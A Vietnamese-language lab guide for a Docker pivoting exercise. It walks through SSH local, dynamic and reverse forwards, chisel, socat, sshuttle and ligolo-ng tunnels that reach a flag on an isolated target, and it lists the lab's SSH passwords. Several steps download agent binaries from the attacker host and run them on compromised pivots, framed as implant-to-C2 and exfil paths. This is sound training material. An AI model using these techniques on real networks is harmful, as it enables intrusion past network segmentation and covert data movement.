# Lab Port-Forwarding & Tunneling

## Topology

```
[attacker]──net1──[pivot1]──net2──[pivot2]──net3──[target:8080]
10.10.1.10        10.10.1.20      10.10.2.20       10.10.3.20
                  10.10.2.10      10.10.3.10
```

**Rules:**
- attacker thấy pivot1 qua net1 (10.10.1.x)
- pivot1 thấy pivot2 qua net2 (10.10.2.x)
- pivot2 thấy target qua net3 (10.10.3.x)
- attacker **KHÔNG** trực tiếp thấy pivot2 hay target

## Credentials

| Host | IP (kề attacker) | SSH Password |
|------|------------------|--------------|
| pivot1 | 10.10.1.20 | pivot1pass |
| pivot2 | 10.10.2.20 | pivot2pass |
| target | 10.10.3.20 | no SSH — Flask only |

---

## Khởi động lab

```bash
docker compose up -d --build
docker compose ps
```

Vào attacker:
```bash
docker exec -it attacker bash
```

Kiểm tra connectivity ban đầu từ attacker:
```bash
ping 10.10.1.20   # pivot1 — OK
ping 10.10.2.20   # pivot2 — FAIL (không thấy)
ping 10.10.3.20   # target — FAIL (không thấy)
curl 10.10.3.20:8080  # FAIL
```

**Lưu ý chung:**
- Lần đầu `ssh` tới mỗi host sẽ hỏi xác nhận fingerprint → gõ `yes`
- `ssh -f` hỏi password **trước** khi chạy nền — gõ password bình thường
- Nếu lệnh báo `Address already in use` → port đã có tunnel cũ, kill nó trước (xem Debug Tips)
- Cuối mỗi bài có mục **Dọn dẹp** — chạy xong để về trạng thái sạch, các bài độc lập nhau, làm theo thứ tự nào cũng được

---

## Bài 1 — SSH Local Port Forward (1 hop)

**Mục tiêu:** Truy cập web trên net2 (pivot2:8080) và web local-only trên pivot1, từ attacker qua pivot1.

```
attacker:9001 → [SSH tunnel qua pivot1] → pivot2:8080 (net2)
attacker:9005 → [SSH tunnel qua pivot1] → 127.0.0.1:8080 (Flask local của pivot1)
```

```bash
# Trên attacker
ssh -L 9001:10.10.2.20:8080 root@10.10.1.20 -N -f
# Password: pivot1pass

curl http://127.0.0.1:9001          # → "Web 02 pivot2"
```

Bonus — Flask trên pivot1 bind `127.0.0.1:8080` (không truy cập được từ ngoài):

```bash
ssh -L 9005:127.0.0.1:8080 root@10.10.1.20 -N -f
curl http://127.0.0.1:9005          # → "Local Web 01"
```

**Giải thích:**
- `-L 9001:10.10.2.20:8080` → bind local port 9001, forward đến 10.10.2.20:8080 qua pivot1
- pivot1 có route đến net2 nên nó kết nối được pivot2
- **Lưu ý:** pivot1 **KHÔNG** có route đến net3 (10.10.3.x) — không thể forward thẳng đến target bằng 1 hop, phải đi qua pivot2 (xem Bài 3)
- `-L 9005:127.0.0.1:8080` → đọc Flask "Local Web 01" trên pivot1 — service chỉ nghe loopback nên SSH forward là cách duy nhất truy cập từ ngoài

**Dọn dẹp** (trên attacker — kill mọi ssh tunnel đã mở):
```bash
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "ssh" ] && kill $p; done
```

---

## Bài 2 — SSH Dynamic SOCKS5 (1 hop)

**Mục tiêu:** SOCKS5 proxy qua pivot1, dùng proxychains truy cập net2.

```bash
# Trên attacker
ssh -D 1080 root@10.10.1.20 -N -f
# Password: pivot1pass

# SOCKS của pivot1 chỉ thấy net1 + net2 → test với pivot2
proxychains4 curl http://10.10.2.20:8080      # → "Web 02 pivot2"

# Có thể dùng curl --socks5
curl --socks5 127.0.0.1:1080 http://10.10.2.20:8080
```

**Lưu ý:** SOCKS qua pivot1 **KHÔNG** tới được net3 (10.10.3.x) vì pivot1 không có route — muốn tới target phải chain SOCKS 2 lớp (xem Bài 3 cách C).

**Dọn dẹp** (trên attacker):
```bash
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "ssh" ] && kill $p; done
```

---

## Bài 3 — Double SSH Tunnel (2 hop)

**Mục tiêu:** Từ attacker, tunnel qua pivot1 → pivot2 → target.

**Lưu ý:** 3 cách dưới là các phương án thay thế — giữa các lần thử chạy block **Dọn dẹp** ở cuối bài để kill tunnel cũ, nếu không sẽ báo `Address already in use`.

### Cách A: Local forward chained

```bash
# Bước 1: forward attacker:2222 → pivot2:22 (qua pivot1)
ssh -L 2222:10.10.2.20:22 root@10.10.1.20 -N -f
# Password: pivot1pass

# Bước 2: forward attacker:9002 → target:8080 (qua pivot2, qua tunnel bước 1)
# root@127.0.0.1 -p 2222 = SSH vào pivot2 qua tunnel
ssh -L 9002:10.10.3.20:8080 root@127.0.0.1 -p 2222 -N -f
# Password: pivot2pass

# Access
curl http://127.0.0.1:9002/flag
```

### Cách B: ProxyJump

```bash
ssh -J root@10.10.1.20 root@10.10.2.20 -L 9002:10.10.3.20:8080 -N -f
# Hỏi lần lượt password pivot1 (pivot1pass) rồi pivot2 (pivot2pass)
curl http://127.0.0.1:9002/flag
```

### Cách C: Dynamic SOCKS chain

```bash
# SOCKS qua pivot1
ssh -D 1080 root@10.10.1.20 -N -f

# SSH qua SOCKS vào pivot2, mở SOCKS thứ 2 trên port 1081
proxychains4 ssh -D 1081 root@10.10.2.20 -N -f
# sửa /etc/proxychains4.conf: socks5 127.0.0.1 1081

proxychains4 curl http://10.10.3.20:8080/flag
```

**Dọn dẹp** (trên attacker — kill mọi tunnel ssh + trả proxychains về SOCKS 1080):
```bash
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "ssh" ] && kill $p; done
sed -i 's/1081/1080/' /etc/proxychains4.conf
```

---

## Bài 4 — Chisel Reverse Tunnel

**Mục tiêu:** Không dùng SSH, dùng Chisel tạo reverse tunnel đến target.

```
target:8080 ←[pivot2 client]← pivot1:9003 ←[pivot1 client]← attacker:9003
```

**Lưu ý:** 1 client chisel trên pivot1 `R:9003:10.10.3.20:8080` sẽ FAIL vì pivot1
không có route đến net3 — phải chain 2 hop chisel qua pivot2.

```bash
# === Trên attacker: chisel server + phục vụ binary ===
chisel server -p 8888 --reverse &
cd /usr/local/bin && python3 -m http.server 9999 &   # serve chisel binary

# === Trên pivot1 (docker exec -it pivot1 bash) ===
wget http://10.10.1.10:9999/chisel -O /tmp/chisel && chmod +x /tmp/chisel
/tmp/chisel server -p 9999 --reverse &                # server hop-2, thấy được qua net2
python3 -m http.server 8000 --directory /tmp &        # relay binary cho pivot2
/tmp/chisel client 10.10.1.10:8888 R:9003:127.0.0.1:9003 &
# → attacker:9003 forward về pivot1:9003

# === Trên pivot2 (docker exec -it pivot2 bash) ===
wget http://10.10.2.10:8000/chisel -O /tmp/chisel && chmod +x /tmp/chisel
# (pivot2 không thấy attacker:9999 — lấy binary từ http server của pivot1 trên net2)
/tmp/chisel client 10.10.2.10:9999 R:9003:10.10.3.20:8080 &
# → pivot1:9003 forward đến target:8080

# === Trên attacker ===
curl http://127.0.0.1:9003/flag
```

**Giải thích:**
- `R:` = reverse forward — bind port phía **server**, kết nối được dial từ phía **client**
- Hop 1: client trên pivot2 reverse-expose `target:8080` về `pivot1:9003` (qua net2)
- Hop 2: client trên pivot1 reverse-expose `127.0.0.1:9003` của chính nó về `attacker:9003` (qua net1)
- Kết quả: `attacker:9003 → pivot1:9003 → target:8080` — 2 tầng chisel, không đụng SSH

**Dọn dẹp:**
```bash
# attacker — kill chisel server + http.server phục vụ binary
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "chisel" ] && kill $p; done
kill $(ss -tlnpH "sport = 9999" | grep -oP 'pid=\K[0-9]+' | head -1) 2>/dev/null

# pivot1 — kill chisel server+client + http.server relay
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "chisel" ] && kill $p; done
kill $(ss -tlnpH "sport = 8000" | grep -oP 'pid=\K[0-9]+' | head -1) 2>/dev/null

# pivot2 — kill chisel client
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "chisel" ] && kill $p; done
```

---

## Bài 5 — socat Relay

**Mục tiêu:** Dùng socat làm relay không cần SSH.

```bash
# Trên pivot2 (docker exec -it pivot2 bash)
socat TCP-LISTEN:8888,fork,reuseaddr TCP:10.10.3.20:8080

# Trên pivot1 (docker exec -it pivot1 bash)
socat TCP-LISTEN:7777,fork,reuseaddr TCP:10.10.2.20:8888

# Trên attacker
curl http://10.10.1.20:7777/flag
```

Mỗi `socat` chạy foreground ở terminal của pivot tương ứng — mở 2 cửa sổ `docker exec`, hoặc thêm `&` để chạy nền.

**Chain:** attacker → pivot1:7777 → pivot2:8888 → target:8080

**Dọn dẹp** (Ctrl+C nếu socat đang foreground, hoặc trên pivot1 và pivot2):
```bash
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "socat" ] && kill $p; done
```

---

## Bài 6 — sshuttle (VPN-over-SSH)

**Mục tiêu:** Route toàn bộ net3 traffic qua SSH, không cần proxychains.

```bash
# Trên attacker — lớp 1: route net2 qua pivot1
sshuttle -r root@10.10.1.20 10.10.2.0/24 --ssh-cmd "ssh -o StrictHostKeyChecking=no"
# Password: pivot1pass — chạy foreground, mở shell khác cho lớp 2 (hoặc thêm &)

# Lớp 2: route net3 qua pivot2 — giờ pivot2 đã reachable qua tunnel lớp 1
sshuttle -r root@10.10.2.20 10.10.3.0/24 --ssh-cmd "ssh -o StrictHostKeyChecking=no"
# Password: pivot2pass

# Giờ truy cập trực tiếp không cần proxy
curl http://10.10.3.20:8080/flag
nc -zv 10.10.3.20 8080
```

**Lưu ý:**
- Route `10.10.3.0/24` qua pivot1 là vô nghĩa — pivot1 không thấy net3. Phải sshuttle lồng: lớp 1 mở đường tới pivot2, lớp 2 mới route được net3.
- sshuttle chỉ tunnel **TCP/UDP** — `ping` (ICMP) **không** đi qua tunnel, ping sẽ vẫn fail. Test bằng `curl`/`nc`.

**Dọn dẹp** (trên attacker — kill sshuttle, nó tự gỡ iptables rules khi thoát):
```bash
for f in /proc/[0-9]*/cmdline; do p=${f#/proc/}; p=${p%/cmdline}; [ "$p" != "$$" ] && tr '\0' ' ' <$f 2>/dev/null | grep -q sshuttle && kill $p; done
```

---

## Bài 7 — SSH Reverse Forward (`-R`)

**Mục tiêu:** Chiều ngược của `-L` — đẩy dịch vụ trên attacker ra ngoài qua pivot. 2 ứng dụng: pivot kéo dịch vụ/payload từ attacker, và pivot được SOCKS thoát ra Internet qua attacker.

```
attacker:8000 (web) → [SSH -R qua pivot1] → pivot1:8899 (mọi host trên net1+net2 truy cập được)
pivot1:1080 (SOCKS) → traffic đi ngược qua tunnel → thoát ra qua attacker
```

### Phần 1: Expose dịch vụ attacker cho cả mạng nội bộ

```bash
# Trên attacker — dựng web server nội bộ
python3 -m http.server 8000 &

# SSH -R: bind port 8899 TRÊN pivot1, forward ngược về attacker:8000
ssh -R 8899:127.0.0.1:8000 root@10.10.1.20 -N -f
# Password: pivot1pass

# Từ pivot2 (docker exec -it pivot2 bash) — truy cập dịch vụ của attacker
# qua IP net2 của pivot1 (pivot2 không thấy net1!):
curl http://10.10.2.10:8899    # → directory listing của attacker
```

### Phần 2: Reverse dynamic SOCKS — pivot1 thoát ra qua attacker

```bash
# Trên attacker — -R 1080 không chỉ định đích → SOCKS server trên pivot1
ssh -R 1080 root@10.10.1.20 -N -f

# Trên pivot1 — mọi traffic qua SOCKS đi ngược tunnel, thoát ra từ attacker
curl --socks5 127.0.0.1:1080 https://ifconfig.me
# → IP public của attacker (NAT docker), KHÔNG phải IP của pivot1
```

**Giải thích:**
- `-R 8899:127.0.0.1:8000` → sshd trên pivot1 listen `0.0.0.0:8899` (nhờ `GatewayPorts yes` trong sshd_config — mặc định `no` chỉ bind 127.0.0.1), kết nối tới nó được forward ngược tunnel về `attacker:8000`
- `-R 1080` (không có đích) → dynamic SOCKS trên pivot1, egress qua attacker — mô phỏng kịch bản pivot không có Internet nhưng attacker có
- Đây là chiều đi của payload/exfil trong thực tế: `-L` kéo vào, `-R` đẩy ra

**Dọn dẹp** (trên attacker — kill ssh + http.server):
```bash
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "ssh" ] && kill $p; done
kill $(ss -tlnpH "sport = 8000" | grep -oP 'pid=\K[0-9]+' | head -1) 2>/dev/null
```

---

## Bài 8 — Ligolo-ng (pivot qua TUN interface)

**Mục tiêu:** Dùng ligolo-ng — tool pivoting hiện đại (chuẩn mới thay sshuttle trong OSCP). `proxy` chạy trên máy mình, `agent` chạy trên host bị chiếm; traffic vào **TUN interface** được đẩy xuống agent rồi đi tiếp bằng chính routing của host đó. Stack nhiều agent = pivot nhiều hop.

```
attacker(ligolo-proxy :11601) ←─agent─ pivot1(ligolo-proxy :11601) ←─agent─ pivot2 → target
         tun "ligolo"                           tun "ligolo"
```

Binary `ligolo-proxy` và `ligolo-agent` đã có sẵn trong `/usr/local/bin` của attacker — phát tán xuống pivots bằng `http.server` như Bài 4.

### Hop 1: proxy trên attacker + agent trên pivot1 → vào net2

```bash
# === attacker terminal 1 — chạy proxy, GIỮ console này mở ===
ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# === attacker terminal 2 (docker exec -it attacker bash mới) — phát binary ===
cd /usr/local/bin && python3 -m http.server 8000 &

# === pivot1 (docker exec -it pivot1 bash) ===
curl -s http://10.10.1.10:8000/ligolo-agent -o /tmp/ligolo-agent
chmod +x /tmp/ligolo-agent
nohup /tmp/ligolo-agent -connect 10.10.1.10:11601 -ignore-cert &
# quay lại terminal 1 attacker thấy: "Agent joined. name=root@pivot1"

# === trong console ligolo của attacker (terminal 1) ===
ligolo-ng » interface_create --name ligolo
ligolo-ng » session
#   ? Specify a session → Enter (chọn agent root@pivot1)
[Agent : root@pivot1] » tunnel_start --tun ligolo
#   → "Starting tunnel to root@pivot1"

# === attacker terminal 2 — route net2 vào TUN rồi test ===
ip route add 10.10.2.0/24 dev ligolo
curl http://10.10.2.20:8080          # → "Web 02 pivot2"
ping -c2 10.10.2.20                  # → OK (ligolo cũng mang được ICMP)
```

### Hop 2: proxy thứ 2 trên pivot1 + agent trên pivot2 → vào net3

```bash
# === pivot1 — tải proxy từ attacker, chạy console thứ 2 (GIỮ mở) ===
curl -s http://10.10.1.10:8000/ligolo-proxy -o /tmp/ligolo-proxy
chmod +x /tmp/ligolo-proxy
/tmp/ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# === pivot1, terminal khác (docker exec -it pivot1 bash) — relay binary cho pivot2 ===
python3 -m http.server 8000 --directory /tmp &

# === pivot2 (docker exec -it pivot2 bash) ===
curl -s http://10.10.2.10:8000/ligolo-agent -o /tmp/ligolo-agent
chmod +x /tmp/ligolo-agent
nohup /tmp/ligolo-agent -connect 10.10.2.10:11601 -ignore-cert &

# === console ligolo TRÊN PIVOT1 ===
ligolo-ng » interface_create --name ligolo
ligolo-ng » session                  # Enter chọn agent root@pivot2
[Agent : root@pivot2] » tunnel_start --tun ligolo

# === pivot1, terminal khác — route net3 vào tun CỦA pivot1 ===
ip route add 10.10.3.0/24 dev ligolo

# === attacker — route net3 vào tun của attacker ===
ip route add 10.10.3.0/24 dev ligolo
curl http://10.10.3.20:8080/flag     # → FLAG{...}
ping -c2 10.10.3.20                  # → OK
```

**Giải thích:**
- Agent không cần root, proxy chỉ cần listen — mô hình "implant gọi về C2".
- Đường đi của gói tin tới net3: attacker → tun → agent-pivot1 → stack mạng của pivot1 (route `10.10.3.0/24 dev ligolo`) → tun-pivot1 → agent-pivot2 → target. **Mỗi hop cần route trên máy đó**.
- `interface_create` tạo TUN ngay trong console (cần `/dev/net/tun` — compose đã map sẵn cho attacker và pivot1). Nếu lỗi, tạo tay: `ip tuntap add dev ligolo mode tun && ip link set ligolo up`.
- Console trên mỗi proxy chỉ quản agent kết nối **trực tiếp** vào nó — muốn hop tiếp, dựng proxy mới trên pivot đó.

**Dọn dẹp** (Ctrl+C trong các console ligolo đang foreground, hoặc kill như dưới):
```bash
# attacker
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "ligolo-proxy" ] && kill $p; done
kill $(ss -tlnpH "sport = 8000" | grep -oP 'pid=\K[0-9]+' | head -1) 2>/dev/null
ip link del ligolo 2>/dev/null; rm -f ligolo-ng.yaml

# pivot1 — kill agent + proxy + http.server relay + tun
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; n=$(cat $f 2>/dev/null); [ "$n" = "ligolo-agent" -o "$n" = "ligolo-proxy" ] && kill $p; done
kill $(ss -tlnpH "sport = 8000" | grep -oP 'pid=\K[0-9]+' | head -1) 2>/dev/null
ip link del ligolo 2>/dev/null; rm -f ligolo-ng.yaml

# pivot2 — kill agent
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "ligolo-agent" ] && kill $p; done
```

---

## Debug Tips

```bash
# attacker không có ps/pgrep (image slim, thiếu procps) — dùng ss + /proc
# Xem port đang listen kèm pid process
ss -tlnp

# Kill tunnel theo port (ví dụ 9001)
kill $(ss -tlnpH "sport = 9001" | grep -oP 'pid=\K[0-9]+' | head -1)

# Xem routing table
ip route show

# Test kết nối đến port
nc -zv 10.10.1.20 22
nc -zv 10.10.3.20 8080

# Kill process theo tên (ssh / chisel / socat — attacker không có pkill)
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "ssh" ] && kill $p; done

# Cách reset mạnh nhất — restart container từ máy host (Windows):
docker restart attacker pivot1 pivot2
# Mọi tunnel/process chết sạch, sshd + Flask tự khởi động lại
```

## Dọn lab

```bash
docker compose down
```
